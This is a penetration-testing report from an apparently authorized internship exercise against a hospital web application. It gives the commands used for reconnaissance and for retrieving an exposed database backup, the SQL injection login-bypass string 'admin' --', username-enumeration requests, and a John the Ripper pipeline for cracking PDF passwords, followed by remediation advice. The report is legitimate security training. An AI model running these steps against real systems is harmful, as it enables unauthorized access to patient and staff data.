<div align="center">

# 🔐W4 Cybersecurity and Ethical Hacking - Black-Box Penetration-Testing Report


</div>

<p align="center">
  <img src="https://img.shields.io/badge/Skill-Cybersecurity-404040?style=flat-square&labelColor=C00000" />
  <img src="https://img.shields.io/badge/Kali%20Linux-v2026.3-E87500?style=flat-square&labelColor=000000&logo=kalilinux&logoColor=white" />
  <img src="https://img.shields.io/badge/Ver-John%20The%20Ripper%20v1.9-0070C0?style=flat-square&labelColor=000000" />
  <img src="https://img.shields.io/badge/Windows%2010-E87500?style=flat-square&labelColor=000000&logo=PCGamingWiki&logoColor=white" />
  <img src="https://img.shields.io/badge/Ver-Johnny%20v2.2-0070C0?style=flat-square&labelColor=000000" />
  <img src="https://img.shields.io/badge/Skill-Password%20Hacking-404040?style=flat-square&labelColor=C00000" />
  <img src="https://img.shields.io/badge/Skill-Dictionary%20Attacks-404040?style=flat-square&labelColor=C00000" />
  <img src="https://img.shields.io/badge/Skill-Catch%20The%20Flag-404040?style=flat-square&labelColor=C00000" />
  <img src="https://img.shields.io/badge/Skill-Hash%20Cracking-404040?style=flat-square&labelColor=C00000" />
  <img src="https://img.shields.io/badge/Ethical%20Hacking-E87500?style=flat-square&labelColor=000000&logo=kalilinux&logoColor=white" />
  <img src="https://img.shields.io/badge/Penetration%20Testing-C00000?style=flat-square&labelColor=000000&logo=kalilinux&logoColor=white" />
  <img src="https://img.shields.io/badge/Networkwalks%20Tool-Hash%20Calculator-238F89?style=flat-square&labelColor=000000" />
  <img src="https://img.shields.io/badge/Networkwalks%20Tool-Password%20Hacker-238F89?style=flat-square&labelColor=000000" />
  <img src="https://img.shields.io/badge/GitHub-404040?style=flat-square&labelColor=0070C0&logo=github&logoColor=white" />
  <img src="https://img.shields.io/badge/NetworkWalks-404040?style=flat-square&labelColor=C00000" />

</p>
# Black-Box Penetration Testing Report

## Mediroza General Hospital

| Assessment | Details |
|:--|:--|
| **Assessment Type** | External Black-Box Web Application Penetration Test |
| **Target** | `https://medirozahospital.com` |
| **Penetration Tester** | **David Ishaya** |
| **Program** | Networkwalks Cybersecurity Internship — Batch B084, Week 4 |
| **Testing Environment** | Kali Linux, Firefox |
| **Overall Risk** | **Critical** |

---

## 01. Executive Summary

I conducted an authorized black-box assessment of the Mediroza General Hospital web application as part of the Networkwalks Cybersecurity Internship. Testing identified an SQL injection weakness in the patient login that enabled authentication bypass, an unauthenticated SQL database backup, and weak password protection on three encrypted pathology reports.

The assessment also confirmed username enumeration, directory listing, and PDF metadata disclosure. The exposed backup contained **30 staff records** and **10 shareholder records**. Metadata recovered from a report independently referenced the same legacy backup directory.

### Findings Overview

| ID | Finding | Severity | CWE |
|:--|:--|:--|:--|
| **F-01** | SQL Injection — Patient Portal Authentication Bypass | **Critical** | CWE-89 |
| **F-02** | Unauthenticated Database Backup Disclosure | **High** | CWE-538 |
| **F-03** | Weak Password Protection on Patient PDFs | **High** | CWE-521 |
| **F-04** | Sensitive PDF Metadata Disclosure | **Medium** | CWE-200 |
| **F-05** | Username Enumeration | **Low** | CWE-204 |
| **F-06** | Directory Listing on Legacy Directory | **Low** | CWE-548 |

---

## 02. Scope & Methodology

**Scope:** The assigned Mediroza General Hospital web application and directly associated files encountered during the Networkwalks-authorized assessment.

**Approach:** Reconnaissance → Scanning & Enumeration → Initial Access → PDF Password Security → PDF Metadata Analysis.

### Tools Used

| Tool | Purpose |
|:--|:--|
| **WHOIS, WhatWeb** | Domain intelligence and web-technology fingerprinting |
| **cURL, Wget** | HTTP inspection, directory discovery, authentication testing and backup retrieval |
| **Firefox / Developer Tools** | Manual login testing, portal verification and evidence collection |
| **grep, awk** | Database schema inspection and metadata-to-record correlation |
| **Networkwalks Hash Calculator** | Extraction of PDF-specific `$pdf$` hashes |
| **Networkwalks Password Cracker** | Dictionary-based PDF password testing |
| **pdf2john, John the Ripper, RockYou** | Offline hash extraction and password recovery verification |
| **qpdf, ExifTool** | Document decryption, encryption checks and metadata examination |

---

## 03. Technical Assessment

### Phase 1 — Reconnaissance

**Objective:** Identify domain information, web-server technology and publicly disclosed application paths.

```bash
whois medirozahospital.com | grep -Ei '^(Domain Name:|Registrar:|Name Server:|DNSSEC:)'
whatweb -v https://medirozahospital.com
curl -I https://medirozahospital.com
curl -s https://medirozahospital.com/robots.txt
```

**Results:** WHOIS identified **NameCheap** as the registrar and reported **unsigned DNSSEC**. WhatWeb fingerprinted **LiteSpeed**, although that request received a `403 Forbidden` response; a separate cURL header request returned `HTTP/2 200`. The `robots.txt` file listed `/patient/`, `/staff/` and `/old/`, providing the paths for further enumeration.

**Figure 01 — WHOIS, web fingerprinting and `robots.txt` discovery**

<img width="1307" height="627" alt="image" src="https://github.com/user-attachments/assets/f64464d9-d14f-4089-9854-f3571e9dff11" />

### Phase 2 — Scanning & Enumeration

**Objective:** Inspect the discovered legacy directory and assess the exposure of its contents.

#### F-06 — Directory Listing

```bash
curl -s https://medirozahospital.com/old/
```

**Result:** The `/old/` directory returned an index listing that disclosed `mediroza_db_backup_2019.sql`.

#### F-02 — Unauthenticated Database Backup Disclosure

```bash
curl -I https://medirozahospital.com/old/mediroza_db_backup_2019.sql
wget https://medirozahospital.com/old/mediroza_db_backup_2019.sql
```

**Result:** The backup was accessible without authentication (`HTTP 200`, `text/x-sql`; **6,346 bytes**).

**Figure 02 — Exposed directory listing and database backup retrieval**

<img width="1318" height="657" alt="image" src="https://github.com/user-attachments/assets/5a56b46f-8f80-45ec-a7db-0ddcae82825d" />

**Database inspection**

```bash
grep 'CREATE TABLE' mediroza_db_backup_2019.sql
less -S mediroza_db_backup_2019.sql
```

The backup contained a `staff` table (**30 records**) and a `shareholders` table (**10 records**). Exposed fields included names, contact details, national identifiers, salaries and ownership information.

**Figure 03 — Staff table structure and populated records**


<img width="1024" height="594" alt="image" src="https://github.com/user-attachments/assets/be281294-e5dc-4164-8274-91a6458e4c37" />


**Figure 04 — Shareholder table structure and populated records**

<img width="1081" height="626" alt="image" src="https://github.com/user-attachments/assets/94b49cf8-9666-489c-9809-89a45b27c250" />

**Impact:** Public access to the database backup disclosed sensitive organizational and financial records. Directory listing made the legacy file easier to discover.

### Phase 3 — Initial Access & SQL Injection

**Objective:** Examine authentication responses, confirm unsafe SQL input handling and assess access to the patient portal.

#### F-05 — Username Enumeration

**Nonexistent username**

```bash
curl -s -X POST https://medirozahospital.com/patient/login.php -d "username=user01&password=invalid_user01" | grep -i "Username not found"
```

**Existing username**

```bash
curl -s -X POST https://medirozahospital.com/patient/login.php -d "username=admin&password=invalid_user01" | grep -i "Incorrect password"
```

| Username | Observed response |
|:--|:--|
| `user01` | `Username not found` |
| `admin` | `Incorrect password` |

Different authentication error messages disclosed whether a username existed.

**Figure 05 — Username enumeration and authentication responses**

<img width="720" height="494" alt="image" src="https://github.com/user-attachments/assets/2dd7899f-a1ee-4195-ae9d-217633425e3c" />

#### F-01 — SQL Injection Authentication Bypass

Malformed input in the `username` parameter produced a **MySQL `mysqli_query()` syntax warning**, indicating unsafe handling of SQL input in the authentication process.

**Login-bypass input used in the username field**

```text
admin' --
```

**Observed result:** The login test provided access to `/patient/portal.php` without a valid password. The portal displayed **My lab reports** and three downloadable, encrypted pathology reports.

**Technical explanation:** The single quote can terminate a string literal in a dynamically constructed SQL statement. When treated as SQL syntax, `--` introduces a comment that can cause a subsequent password condition to be ignored. This describes the likely mechanism observed during black-box testing; the server-side SQL source was not available for inspection.

**Figure 06 — SQL syntax error disclosed by the patient login**

<img width="720" height="494" alt="image" src="https://github.com/user-attachments/assets/50842e5d-8bd7-438b-9200-a32468848dd4" />

**Figure 07 — Patient portal access and available pathology reports**

<img width="1220" height="504" alt="image" src="https://github.com/user-attachments/assets/18466966-b9d8-4218-987a-e0e74fdc55ec" />

**Impact:** The authentication weakness permitted access to protected portal functionality and retrieval of the encrypted pathology reports. Access to those reports is documented as the impact of F-01, not counted as a separate independently verified authorization flaw.

### Phase 4 — PDF Password Security

**Objective:** Identify document encryption, extract PDF password-auditing hashes and evaluate password strength.

#### F-03 — Weak PDF Password Protection

**PDF encryption inspection**

```bash
exiftool -FileName -PDFVersion -Encryption ~/Downloads/patient_report_{1,2,3}.pdf
```

**Result:** All three were PDF 1.4 files using **Standard V2.3 (128-bit)** encryption.

**PDF hash extraction**

```bash
for f in ~/Downloads/patient_report_{1,2,3}.pdf; do perl /usr/share/john/pdf2john.pl "$f"; done
```

The `$pdf$` hashes were also extracted with **Networkwalks Hash Calculator** and tested using **Networkwalks Password Cracker**. John the Ripper provided offline verification with the RockYou dictionary.

**Figure 08 — PDF hash extraction using Networkwalks Hash Calculator**

<img width="957" height="632" alt="image" src="https://github.com/user-attachments/assets/84c35ab5-39ab-41f8-86eb-d640c6d8ae49" />

**John the Ripper verification — Report 3**

```bash
(
  h=$(mktemp); p=$(mktemp)
  trap 'rm -f "$h" "$p"' EXIT
  perl /usr/share/john/pdf2john.pl ~/Downloads/patient_report_3.pdf | sed 's/\*4294967292\*/\*-4\*/' > "$h"
  gzip -dc /usr/share/wordlists/rockyou.txt.gz | john --stdin --format=PDF --pot="$p" "$h"
  john --show --format=PDF --pot="$p" "$h" | tail -n 1
)
```

The PDF permissions field required conversion from its unsigned representation before John accepted the extracted hash.

| Document | Encryption | Password recovery |
|:--|:--|:--|
| `patient_report_1.pdf` | Standard V2.3 (128-bit) | Successful |
| `patient_report_2.pdf` | Standard V2.3 (128-bit) | Successful |
| `patient_report_3.pdf` | Standard V2.3 (128-bit) | Successful |



**Opened report evidence — three PDFs**
<img width="406" height="539" alt="image" src="https://github.com/user-attachments/assets/2eac785e-84b4-42f7-85c3-daf3e7b48a0d" />


------------------
<img width="439" height="541" alt="image" src="https://github.com/user-attachments/assets/2799c268-3e52-4031-9a4b-75c8d16387f9" />

---------------------
<img width="401" height="526" alt="image" src="https://github.com/user-attachments/assets/2c2ae494-00e9-420a-94b0-a1101676105e" />

---------------
**Impact:** All three report passwords were recovered through dictionary testing, reducing the confidentiality provided by password-based encryption after the documents were obtained.

### Phase 5 — PDF Metadata Analysis

**Objective:** Examine metadata from all three decrypted PDFs and correlate internal identifiers with database records.


<img width="1334" height="625" alt="image" src="https://github.com/user-attachments/assets/8a44453f-827a-404e-a460-37061e169793" />


**Observed metadata**

| Source | Finding |
|:--|:--|
| Reports 1 and 2 | Author: `Mediroza Diagnostics Lab` |
| Report 3 | Author: `j.malik` |
| All three reports | Creator: `Mediroza CMS 1.4.2`; Producer: `Mediroza Lab Reporting Module` |
| Report 3 comment | `DB backup moved to /old before site migration, do not delete` |


```

## 04. Findings & Remediation

| Finding | Recommended action |
|:--|:--|
| **F-01 — SQL Injection** | Replace string-built queries with parameterized statements, verify passwords separately and consistently, suppress database error details and regression-test authentication. |
| **F-02 — Exposed Database Backup** | Remove SQL dumps from publicly served directories; restrict backup storage and review exposed deployment artifacts. |
| **F-03 — Weak PDF Passwords** | Enforce strong, unique document passwords and authenticated, user-specific access to downloads. |
| **F-04 — PDF Metadata** | Strip internal author identifiers, comments and unnecessary software metadata before distributing reports. |
| **F-05 — Username Enumeration** | Use the same error response for failed logins; apply rate limiting and monitoring. |
| **F-06 — Directory Listing** | Disable directory indexing and restrict legacy paths. |

**Remediation priority:** Fix authentication and remove the public backup first, followed by report security and information-disclosure weaknesses.

---

## 05. Conclusion

The assessment demonstrated how weaknesses in authentication,
 file exposure and PDF password protection can compound the impact of a web application compromise.
 The highest-priority issues were patient-portal authentication bypass and the publicly accessible SQL backup.
The recommended fixes focus on secure query handling, proper file and report access controls,
strong document protection, and metadata sanitization.


---



# 👤 Author

**David Ishaya**\
Cybersecurity  intern Batch( B084)

LinkedIn: [https://www.linkedin.com/in/davetrypiq)

---

## 📌 Project Information

**Program Name:** Cybersecurity  Internship Program at Networkwalks |**Week:** 04 | **Project:** penetration testing
 

